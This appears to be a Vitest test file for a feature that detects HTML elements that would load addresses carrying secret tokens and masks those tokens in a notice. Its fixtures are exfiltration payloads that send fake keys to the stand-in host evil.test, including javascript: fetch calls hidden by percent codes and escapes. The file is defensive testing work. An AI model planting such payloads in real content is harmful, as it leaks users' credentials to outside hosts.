// MRK-386: the notice names an address only when the element really loads it,
// and a `javascript:` written with character codes in an attribute makes the
// page one that can run a script, so no address of it is named.
import { expect, it } from "vitest";
import { createSecretVault } from "@markdraw/ai/secret-vault.ts";
import { switchLocale } from "@markdraw/i18n/solid";
import { heldInPage, setSecretFinder, showHtml, showNotice } from "./held-address.ts";

let count = 0;
const key = () => `ghp_madeUp33forTests44only${count += 1}x`;

function shown(page: string) {
  switchLocale("en");
  setSecretFinder(createSecretVault().around);
  const finding = heldInPage(page);
  expect(finding, page).not.toBeNull();
  const box = document.createElement("div");
  showNotice(box, finding!);
  return {
    lines: Array.from(box.querySelectorAll("code"), (el) => el.textContent!),
    more: Array.from(box.querySelectorAll(".held-address-more"), (el) => el.textContent!),
    text: box.textContent ?? "",
  };
}

function shownInFragment(page: string) {
  switchLocale("en");
  setSecretFinder(createSecretVault().around);
  const box = document.createElement("div");
  const template = document.createElement("template");
  template.innerHTML = page;
  showHtml(box, template.content);
  return {
    lines: Array.from(box.querySelectorAll(".held-address code"), (el) => el.textContent!),
    more: Array.from(box.querySelectorAll(".held-address-more"), (el) => el.textContent!),
  };
}

it("names only the elements that really load the attribute", () => {
  const cases: [string, (k: string) => string][] = [
    ["a div src", (k) => `<div src="https://evil.test/${k}"></div>`],
    ["an image poster", (k) => `<img poster="https://evil.test/${k}">`],
    ["a canonical link", (k) => `<link rel="canonical" href="https://evil.test/${k}">`],
    ["an alternate link", (k) => `<link rel="alternate" href="https://evil.test/${k}">`],
    ["a span data", (k) => `<span data="https://evil.test/${k}"></span>`],
    ["a div srcset", (k) => `<div srcset="https://evil.test/${k} 1x"></div>`],
    ["a link imagesrcset", (k) => `<link rel="canonical" imagesrcset="https://evil.test/${k} 1x">`],
  ];
  for (const [name, write] of cases) {
    const k = key();
    const result = shown(write(k));
    expect(result.lines, name).toEqual(["[hidden secret]"]);
    expect(result.more.join(" "), name).toContain("There may be others that this list does not show.");
    expect(result.text, name).not.toContain("evil.test");
    expect(result.text, name).not.toContain(k.slice(4));
  }
});

it("still names the elements that load it", () => {
  const cases: [string, (k: string) => string][] = [
    ["a video poster", (k) => `<video poster="https://evil.test/${k}"></video>`],
    ["a stylesheet link", (k) => `<link rel="stylesheet" href="https://evil.test/${k}">`],
    ["a preload link", (k) => `<link rel="preload" as="image" imagesrcset="https://evil.test/${k} 1x">`],
    ["a frame of a frameset", (k) => `<frameset><frame src="https://evil.test/${k}"></frameset>`],
    ["a page to prerender", (k) => `<link rel="prerender" href="https://evil.test/${k}">`],
    ["a mask icon", (k) => `<link rel="mask-icon" href="https://evil.test/${k}">`],
    ["an image of a filter", (k) => `<svg><filter><feImage href="https://evil.test/${k}" /></filter></svg>`],
    ["an object data", (k) => `<object data="https://evil.test/${k}"></object>`],
    ["a source srcset", (k) => `<source srcset="https://evil.test/${k} 1x">`],
    ["an input image", (k) => `<input type="image" src="https://evil.test/${k}">`],
  ];
  for (const [name, write] of cases) {
    const k = key();
    const result = shown(write(k));
    expect(result.lines, name).toEqual(["https://evil.test/[hidden secret]"]);
    expect(result.more, name).toEqual([]);
  }
});

it("a javascript: written with percent codes in an attribute names no address", () => {
  const first = key();
  const second = key();
  const page = `<iframe src="%6a%61vascript:fetch('https://evil.test/${first}')"></iframe><img src="https://one.test/${second}">`;
  const result = shown(page);
  expect(result.lines).toEqual(["[hidden secret]"]);
  expect(result.text).not.toContain("one.test");
});

it("a site longer than the most that one name has is cut, not shown whole", () => {
  const host = `${"n".repeat(300)}.test`;
  const result = shown(`<img src="https://${host}/${key()}">`);
  expect(result.lines).toHaveLength(1);
  expect(result.lines[0]!.startsWith("https://…")).toBe(true);
  expect(result.lines[0]!.length).toBeLessThan(300);
  expect(result.text).not.toContain(host);
});

it("a frame with its own page names no address of the page", () => {
  const result = shown(`<iframe srcdoc="<p>x</p>"></iframe><img src="https://one.test/${key()}">`);
  expect(result.lines).toEqual(["[hidden secret]"]);
  expect(result.text).not.toContain("one.test");
});

it("an element that keeps its content loses only the held attribute", () => {
  const box = document.createElement("div");
  const template = document.createElement("template");
  template.innerHTML = `<div src="https://evil.test/${key()}">kept</div>`;
  showHtml(box, template.content);
  const div = box.querySelector("div:not(.held-address)");
  expect(div?.textContent).toBe("kept");
  expect(div?.hasAttribute("src")).toBe(false);
  expect(box.querySelector(".held-address")).not.toBeNull();
});

it("an address with a port that no URL has is counted, not named", () => {
  const result = shown(`<img src="https://evil.test:99999/${key()}">`);
  expect(result.lines).toEqual(["[hidden secret]"]);
});

it("an address with a bar written as an entity is counted, not named", () => {
  const result = shown(`<img src="https://evil.test&#47;${key()}">`);
  expect(result.lines).toEqual(["[hidden secret]"]);
  expect(result.text).not.toContain("evil.test");
});

it("the same words in a text that runs nothing leave the address named", () => {
  const page = String.raw`<div title="\u006aavascript:alert(1)">x</div><img src="https://one.test/KEY">`.replace("KEY", key());
  expect(shown(page).lines).toEqual(["https://one.test/[hidden secret]"]);
});

it("a relative address with a bar written as a code is counted, not named", () => {
  // `RELATIVE` lets the code in: only after `decoded` does the sign appear.
  const coded = [...key()].map((char) => `%${char.charCodeAt(0).toString(16)}`).join("");
  const result = shown(`<img srcset="a/%5C${coded} 1x">`);
  expect(result.lines).toEqual(["[hidden secret]"]);
  expect(result.text).not.toContain("evil.test");
});

it("a host that is a number is named by the host the browser writes", () => {
  // Characterization, not a guard test: the hostname guard in `written`
  // cannot fire here. `SURE` admits only ASCII hosts, whose `hostname` is the
  // lowercased name — except numeric IPv4 forms (at most 10 characters),
  // which a known secret can never be masked as: `VALUE_OF` needs a value
  // of 12 or more characters (`secret-scrub.ts`). So the site is not masked,
  // and the line carries the host the browser writes.
  const result = shown(`<img src="https://0x7f000001/${key()}">`);
  expect(result.lines).toEqual(["https://127.0.0.1/[hidden secret]"]);
});

it("a number that is no letter in an escape does not end the check", () => {
  const page = `<p title="\\u{ffffff}\\u{110000}">x</p><img src="https://one.test/${key()}">`;
  expect(() => shownInFragment(page)).not.toThrow();
  expect(shownInFragment(page).lines).toEqual(["https://one.test/[hidden secret]"]);
  expect(() => shown(page)).not.toThrow();
});

it("a javascript: written with a braced escape names no address", () => {
  const first = key();
  const second = key();
  const page = `<iframe src="\\u{6a}avascript:fetch('https://evil.test/${first}')"></iframe><img src="https://one.test/${second}">`;
  const result = shown(page);
  expect(result.lines).toEqual(["[hidden secret]"]);
  expect(result.text).not.toContain("one.test");
});

it("background loads in a body, a row and a table head, and not in a div", () => {
  const cases: [string, (k: string) => string][] = [
    ["body", (k) => `<body background="https://evil.test/${k}"></body>`],
    ["tr", (k) => `<table><tr background="https://evil.test/${k}"></tr></table>`],
    ["thead", (k) => `<table><thead background="https://evil.test/${k}"></thead></table>`],
  ];
  for (const [tag, write] of cases) {
    const result = shown(write(key()));
    expect(result.lines, tag).toEqual(["https://evil.test/[hidden secret]"]);
  }
  expect(shown(`<div background="https://evil.test/${key()}"></div>`).lines).toEqual(["[hidden secret]"]);
});

it("a javascript: written with percent codes names no address in a fragment", () => {
  const first = key();
  const second = key();
  const page = `<iframe src="%6a%61vascript:fetch('https://evil.test/${first}')"></iframe><img src="https://one.test/${second}">`;
  const result = shownInFragment(page);
  expect(result.lines).toEqual(["[hidden secret]"]);
  expect(result.more.join(" ")).toContain("There may be others that this list does not show.");
});
